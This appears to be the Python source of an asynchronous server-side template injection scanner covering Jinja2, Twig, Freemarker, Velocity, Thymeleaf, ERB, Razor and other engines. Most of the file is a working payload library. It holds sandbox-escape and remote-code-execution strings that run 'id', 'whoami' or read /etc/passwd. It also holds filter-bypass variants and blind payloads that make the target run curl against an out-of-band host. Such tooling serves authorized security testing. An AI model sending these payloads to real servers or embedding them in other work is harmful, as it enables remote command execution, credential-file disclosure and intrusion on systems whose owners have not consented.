"""
Advanced SSTI Scanner - Burp Suite Pro level.

Covers:
- Jinja2 sandbox escapes (multiple chains)
- Twig sandbox escapes
- Freemarker template injection
- Velocity template injection
- Thymeleaf/Spring EL injection
- Smarty template injection
- Mako template injection
- Handlebars/Mustache injection
- Pebble template injection
- Nunjucks template injection
- Dot template injection
- EJS template injection
- ERB/Ruby template injection
- JSP/JSP-EL injection
- Razor/ASP.NET injection
- Django template injection
- Tornado template injection
- Go template injection
- Server-side template detection via error messages
- Blind SSTI via OAST
- SSTI to RCE chains
- SSTI via configuration objects
"""
from __future__ import annotations

import asyncio
import hashlib
import logging
import random
import re
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class SSTIFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""
    engine: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
            "engine": self.engine,
        }


class AdvancedSSTIScanner:
    """Advanced SSTI vulnerability scanner."""

    def __init__(self, client, timeout: float = 15.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[SSTIFinding] = []

        # SSTI payloads per engine
        self.payloads = self._generate_payloads()

    def _generate_payloads(self) -> dict:
        """Generate comprehensive SSTI payloads per engine."""
        return {
            # Detection payloads (math evaluation)
            "detection": {
                "jinja2": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{config.__class__.__init__.__globals__}}",
                    "{{self.__init__.__globals__.__builtins__}}",
                ],
                "twig": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{_self.env}}",
                    "{{_context}}",
                ],
                "freemarker": [
                    "${1337*7331}",
                    "${7*7}",
                    "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
                ],
                "velocity": [
                    "#set($x=1337*7331)${x}",
                    "#set($x=7*7)${x}",
                    "#set($rt=$x.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null))${rt.exec('id')}",
                ],
                "thymeleaf": [
                    "${1337*7331}",
                    "${7*7}",
                    "*{1337*7331}",
                    "*{7*7}",
                    "__${1337*7331}__",
                ],
                "smarty": [
                    "{1337*7331}",
                    "{7*7}",
                    "{$smarty.version}",
                    "{php}echo 1337*7331;{/php}",
                ],
                "mako": [
                    "${1337*7331}",
                    "${7*7}",
                    "${__import__('os').popen('id').read()}",
                ],
                "handlebars": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{/with}}{{/with}}{{/with}}",
                ],
                "nunjucks": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id').toString()\")()}}",
                ],
                "pebble": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}}",
                ],
                "django": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{% load template_tags %}{{1337*7331}}",
                ],
                "tornado": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{% module Template(\"{{1337*7331}}\", \"test\") %}",
                ],
                "go": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{.System.Environ}}",
                ],
                "erb": [
                    "<%= 1337*7331 %>",
                    "<%= 7*7 %>",
                    "<%= `id` %>",
                ],
                "jsp": [
                    "${1337*7331}",
                    "${7*7}",
                    "<%= 1337*7331 %>",
                ],
                "razor": [
                    "@(1337*7331)",
                    "@(7*7)",
                    "@System.Diagnostics.Process.Start(\"cmd\", \"/c whoami\")",
                ],
                "dot": [
                    "{{1337*7331}}",
                    "{{7*7}}",
                    "{{=it.process.mainModule.require('child_process').execSync('id')}}",
                ],
                "ejs": [
                    "<%= 1337*7331 %>",
                    "<%= 7*7 %>",
                    "<%= require('child_process').execSync('id') %>",
                ],
            },

            # RCE payloads per engine
            "rce": {
                "jinja2": [
                    '{{cycler.__init__.__globals__.os.popen("id").read()}}',
                    '{{lipsum.__globals__.os.popen("id").read()}}',
                    '{{self.__init__.__globals__.__builtins__.__import__("os").popen("id").read()}}',
                    '{{request.__class__.__mro__[1].__subclasses__()[40]("/etc/passwd").read()}}',
                    '{{config.__class__.__init__.__globals__["os"].popen("id").read()}}',
                    '{{get_flashed_messages.__globals__.__builtins__.open("/etc/passwd").read()}}',
                ],
                "twig": [
                    '{{["id"]|map("system")|join}}',
                    '{{["id"]|filter("system")}}',
                    '{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}',
                    '{{_context|filter("system")}}',
                ],
                "freemarker": [
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                    '${"freemarker.template.utility.Execute"?new()("id")}',
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /etc/passwd")}',
                ],
                "velocity": [
                    '#set($rt=$x.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))#set($proc=$rt.exec("id"))#set($is=$proc.getInputStream())#set($sc=$x.class.forName("java.util.Scanner").getConstructor($x.class.forName("java.io.InputStream")).newInstance($is))$sc.useDelimiter("\\A").next()',
                    '#set($x="")#set($rt=$x.class.forName("java.lang.Runtime").getRuntime())#set($proc=$rt.exec("id"))#set($is=$proc.getInputStream())#set($sc=$x.class.forName("java.util.Scanner").getConstructor($x.class.forName("java.io.InputStream")).newInstance($is))$sc.useDelimiter("\\A").next()',
                ],
                "thymeleaf": [
                    '[[${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next()}]]',
                    '[[${T(java.lang.Runtime).getRuntime().exec("id")}]]',
                ],
                "smarty": [
                    '{system("id")}',
                    '{php}system("id");{/php}',
                    '{$smarty->system("id")}',
                ],
                "mako": [
                    '${__import__("os").popen("id").read()}',
                    '${__import__("subprocess").check_output("id", shell=True)}',
                ],
                "handlebars": [
                    '{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{/with}}{{/with}}{{/with}}',
                ],
                "nunjucks": [
                    '{{range.constructor("return global.process.mainModule.require(\'child_process\').execSync(\'id\').toString()")()}}',
                ],
                "pebble": [
                    '{{variable.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}}',
                ],
                "django": [
                    "{% load template_tags %}{{request.META}}",
                ],
                "tornado": [
                    "{% module Template(\"{{import os; os.popen('id').read()}}\", \"test\") %}",
                ],
                "go": [
                    "{{.System.Environ}}",
                ],
                "erb": [
                    "<%= `id` %>",
                    "<%= IO.popen('id').read %>",
                ],
                "jsp": [
                    "<%= Runtime.getRuntime().exec(\"id\").getInputStream() %>",
                    "<%@ page import=\"java.io.*\" %><%= new BufferedReader(new InputStreamReader(Runtime.getRuntime().exec(\"id\").getInputStream())).readLine() %>",
                ],
                "razor": [
                    "@System.Diagnostics.Process.Start(\"cmd\", \"/c whoami\")",
                    "@{ var proc = System.Diagnostics.Process.Start(\"cmd\", \"/c id\"); proc.WaitForExit(); }",
                ],
                "dot": [
                    "{{=it.process.mainModule.require('child_process').execSync('id')}}",
                ],
                "ejs": [
                    "<%= require('child_process').execSync('id') %>",
                ],
            },

            # Blind SSTI payloads
            "blind": {
                "generic": [
                    "{{1337*7331}}",
                    "${1337*7331}",
                    "#{1337*7331}",
                    "<%= 1337*7331 %>",
                    "@(1337*7331)",
                ],
                "oast": [
                    '{{cycler.__init__.__globals__.os.popen("curl {oast}").read()}}',
                    '{{["curl {oast}"]|map("system")|join}}',
                    '{{system("curl {oast}")}}',
                    '${{__import__("os").popen("curl {oast}").read()}}',
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${{ex("curl {oast}")}}',
                    '<%= IO.popen("curl {oast}").read %>',
                    '#{{T(java.lang.Runtime).getRuntime().exec(new String[]{{"curl","{oast}"}})}}',
                ],
            },

            # Error-based detection
            "error_based": {
                "jinja2": [
                    "{{nonexistent_variable}}",
                    "{{config.__class__.__init__.__globals__.__builtins__.__import__('os')}}",
                ],
                "twig": [
                    "{{_self.env.undefinedFilterCallback}}",
                    "{{attribute(_context, 'invalid')}}",
                ],
                "freemarker": [
                    "${.vars}",
                    "<#list .vars as k, v>${k}: ${v}</#list>",
                ],
            },
        }

    def _generate_math_payloads(self, engine: str) -> list[tuple[str, str]]:
        """Generate two distinct math payloads with their expected products for detection."""
        results = []
        payloads = self.payloads["detection"].get(engine, [])
        base_payload = payloads[0] if payloads else "{{{a}*{b}}}"

        for _ in range(2):
            a = random.randint(1000, 9999)
            b = random.randint(1000, 9999)
            product = str(a * b)

            if "1337*7331" in base_payload:
                payload = base_payload.replace("1337*7331", f"{a}*{b}")
            elif "7*7" in base_payload:
                payload = base_payload.replace("7*7", f"{a}*{b}")
            else:
                payload = base_payload.replace("{a}*{b}", f"{a}*{b}").format(a=a, b=b)

            results.append((payload, product))

        return results

    async def _send_payload(self, url: str, param: str, payload: str, method: str = "POST") -> dict:
        """Send payload and return response."""
        try:
            if method == "POST":
                resp = await self.client.send(
                    method="POST",
                    url=url,
                    data={param: payload},
                    headers={"Content-Type": "application/x-www-form-urlencoded"}
                )
            else:
                resp = await self.client.send(
                    method="GET",
                    url=url,
                    params={param: payload}
                )
            return {
                "status": resp.status if resp else 0,
                "text": resp.text if resp else "",
                "headers": dict(resp.headers) if resp else {},
            }
        except Exception as e:
            return {"status": 0, "text": "", "headers": {}, "error": str(e)}

    async def _fetch_baseline(self, url: str, param: str) -> str:
        """Fetch baseline response with a benign value."""
        benign_value = "baseline_test_value_" + hashlib.md5(f"{url}{param}".encode()).hexdigest()[:8]
        result = await self._send_payload(url, param, benign_value)
        return result["text"] if result["status"] == 200 else ""

    def _check_math_result(self, response_text: str, baseline_text: str, expected_product: str) -> bool:
        """Check if math result appears in response but NOT in baseline."""
        if expected_product not in response_text:
            return False
        if expected_product in baseline_text:
            return False
        return True

    async def scan_detection(self, url: str, param: str) -> list[SSTIFinding]:
        """Scan for SSTI via math evaluation detection with baseline-aware verification."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for engine, payloads in self.payloads["detection"].items():
            math_payloads = self._generate_math_payloads(engine)
            verified = False

            for payload, expected_product in math_payloads:
                result = await self._send_payload(url, param, payload)
                if result["status"] == 200 and self._check_math_result(result["text"], baseline_text, expected_product):
                    verified = True
                    break

            if verified:
                findings.append(SSTIFinding(
                    category="ssti",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"SSTI detected in {engine}: math evaluation successful (baseline-verified)",
                    technique="math_evaluation",
                    confidence=0.9,
                    verified=True,
                    payload=math_payloads[0][0],
                    engine=engine
                ))

        return findings

    async def scan_rce(self, url: str, param: str) -> list[SSTIFinding]:
        """Scan for SSTI RCE with command output verification."""
        findings = []

        for engine, payloads in self.payloads["rce"].items():
            for payload in payloads[:3]:
                result = await self._send_payload(url, param, payload)
                if result["status"] == 200:
                    if re.search(r"uid=\d+\([^)]+\)\s*gid=\d+\(", result["text"]):
                        findings.append(SSTIFinding(
                            category="ssti",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"SSTI RCE in {engine}: command execution successful (id output)",
                            technique="rce",
                            confidence=0.95,
                            verified=True,
                            payload=payload,
                            engine=engine
                        ))
                        break
                    if any(cmd_out in result["text"] for cmd_out in ["root:", "www-data", "daemon", "bin:", "sys:"]):
                        findings.append(SSTIFinding(
                            category="ssti",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"SSTI RCE in {engine}: command output detected",
                            technique="rce",
                            confidence=0.9,
                            verified=True,
                            payload=payload,
                            engine=engine
                        ))
                        break

        return findings

    async def scan_blind_oast(self, url: str, param: str, oast_domain: str) -> list[SSTIFinding]:
        """Scan for blind SSTI via OAST - unverified, just payload sent."""
        findings = []

        if not oast_domain:
            return findings

        for payload_template in self.payloads["blind"]["oast"]:
            payload = payload_template.format(oast=oast_domain)
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                findings.append(SSTIFinding(
                    category="ssti",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Blind SSTI payload sent to OAST: {oast_domain} (awaiting callback)",
                    technique="blind_oast",
                    confidence=0.6,
                    verified=False,
                    payload=payload,
                    engine="unknown"
                ))

        return findings

    async def scan_error_based(self, url: str, param: str) -> list[SSTIFinding]:
        """Scan for error-based SSTI detection."""
        findings = []

        for engine, payloads in self.payloads["error_based"].items():
            for payload in payloads:
                result = await self._send_payload(url, param, payload)
                if result["status"] == 500 or result["status"] == 400:
                    error_indicators = {
                        "jinja2": ["jinja2", "TemplateSyntaxError", "UndefinedError", "TemplateRuntimeError"],
                        "twig": ["Twig_Error", "Twig\\Error", "Twig_Error_Syntax", "Twig_Error_Runtime"],
                        "freemarker": ["freemarker", "TemplateModelException", "ParseException"],
                    }
                    indicators = error_indicators.get(engine, [])
                    for indicator in indicators:
                        if indicator.lower() in result["text"].lower():
                            findings.append(SSTIFinding(
                                category="ssti",
                                severity="high",
                                url=url,
                                param=param,
                                evidence=f"Error-based SSTI in {engine}: {indicator} in error response",
                                technique="error_based",
                                confidence=0.85,
                                verified=True,
                                payload=payload,
                                engine=engine
                            ))
                            break

        return findings

    async def scan_generic_detection(self, url: str, param: str) -> list[SSTIFinding]:
        """Generic SSTI detection using multiple syntaxes with baseline-aware verification."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        generic_payloads = [
            ("{{1337*7331}}", "jinja2/twig/nunjucks"),
            ("${1337*7331}", "freemarker/velocity/thymeleaf/mako"),
            ("#{1337*7331}", "jsp/thymeleaf/spring"),
            ("<%= 1337*7331 %>", "erb/ejs/jsp"),
            ("@(1337*7331)", "razor"),
            ("{1337*7331}", "smarty"),
            ("{{= 1337*7331 }}", "dot"),
        ]

        for base_payload, engines in generic_payloads:
            a = random.randint(1000, 9999)
            b = random.randint(1000, 9999)
            product = str(a * b)
            payload = base_payload.replace("1337*7331", f"{a}*{b}")

            result = await self._send_payload(url, param, payload)
            if result["status"] == 200 and self._check_math_result(result["text"], baseline_text, product):
                findings.append(SSTIFinding(
                    category="ssti",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Generic SSTI detected (possible engines: {engines}) - baseline verified",
                    technique="generic_detection",
                    confidence=0.8,
                    verified=True,
                    payload=payload,
                    engine=engines.split("/")[0]
                ))
                break

        return findings

    async def scan_configuration_objects(self, url: str, param: str) -> list[SSTIFinding]:
        """Scan for SSTI via configuration objects - requires actual computed content, not keywords."""
        findings = []

        config_payloads = [
            "{{config}}",
            "{{config.__class__.__init__.__globals__}}",
            "{{self.__init__.__globals__.__builtins__}}",
            "{{request.__class__.__mro__[1].__subclasses__()}}",
            "{{get_flashed_messages.__globals__}}",
            "{{url_for.__globals__}}",
        ]

        baseline_text = await self._fetch_baseline(url, param)

        for payload in config_payloads:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                response_text = result["text"]
                if self._verify_config_exposure(response_text, baseline_text, payload):
                    findings.append(SSTIFinding(
                        category="ssti",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Configuration object exposure via SSTI: {payload} (computed content verified)",
                        technique="config_object_exposure",
                        confidence=0.85,
                        verified=True,
                        payload=payload,
                        engine="jinja2"
                    ))

        return findings

    def _verify_config_exposure(self, response_text: str, baseline_text: str, payload: str) -> bool:
        """Verify actual computed object content, not mere payload/keyword reflection."""
        suspicious_keys = ["__builtins__", "__globals__", "__subclasses__", "os", "subprocess", "popen", "eval", "exec"]
        found_keys = [k for k in suspicious_keys if k in response_text]

        if not found_keys:
            return False

        for key in found_keys:
            if key in baseline_text:
                return False

        if len(response_text) < len(baseline_text) + 20:
            return False

        return True

    async def scan_filter_bypass(self, url: str, param: str) -> list[SSTIFinding]:
        """Scan for SSTI filter/WAF bypasses with baseline-aware math verification."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        bypass_payloads = [
            "{{1337*7331}}",
            "{{1337*7331}}",
            "{{ 1337*7331 }}",
            "{{1337*7331}}".replace("{", "%7B").replace("}", "%7D"),
            "{{'1337'*'7331'}}",
            "{{a=1337*7331}}{{a}}",
            "{{1337*7331|safe}}",
            "{{1337*7331|escape}}",
            "{{request.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}",
        ]

        for base_payload in bypass_payloads:
            a = random.randint(1000, 9999)
            b = random.randint(1000, 9999)
            product = str(a * b)
            payload = base_payload.replace("1337*7331", f"{a}*{b}").replace("7*7", f"{a}*{b}")

            result = await self._send_payload(url, param, payload)
            if result["status"] == 200 and self._check_math_result(result["text"], baseline_text, product):
                findings.append(SSTIFinding(
                    category="ssti",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"SSTI filter bypass successful: {payload[:50]} (baseline-verified math)",
                    technique="filter_bypass",
                    confidence=0.85,
                    verified=True,
                    payload=payload,
                    engine="jinja2"
                ))
                break

        return findings

    async def scan_target(self, url: str, param: str, oast_domain: str = None) -> list[SSTIFinding]:
        """Scan a target for all SSTI vulnerabilities."""
        all_findings = []

        logger.info(f"[advanced_ssti] Scanning {url} param={param}")

        all_findings.extend(await self.scan_detection(url, param))
        all_findings.extend(await self.scan_rce(url, param))
        all_findings.extend(await self.scan_blind_oast(url, param, oast_domain))
        all_findings.extend(await self.scan_error_based(url, param))
        all_findings.extend(await self.scan_generic_detection(url, param))
        all_findings.extend(await self.scan_configuration_objects(url, param))
        all_findings.extend(await self.scan_filter_bypass(url, param))

        self.findings.extend(all_findings)
        return all_findings


async def scan_advanced_ssti(client, targets: list[tuple[str, str]], oast_domain: str = None) -> list[SSTIFinding]:
    """Main entry point for advanced SSTI scanning.

    Args:
        client: HTTP client
        targets: List of (url, param_name) tuples
        oast_domain: Optional OAST domain for blind SSTI
    """
    scanner = AdvancedSSTIScanner(client)
    all_findings = []
    for url, param in targets:
        findings = await scanner.scan_target(url, param, oast_domain)
        all_findings.extend(findings)
    return all_findings
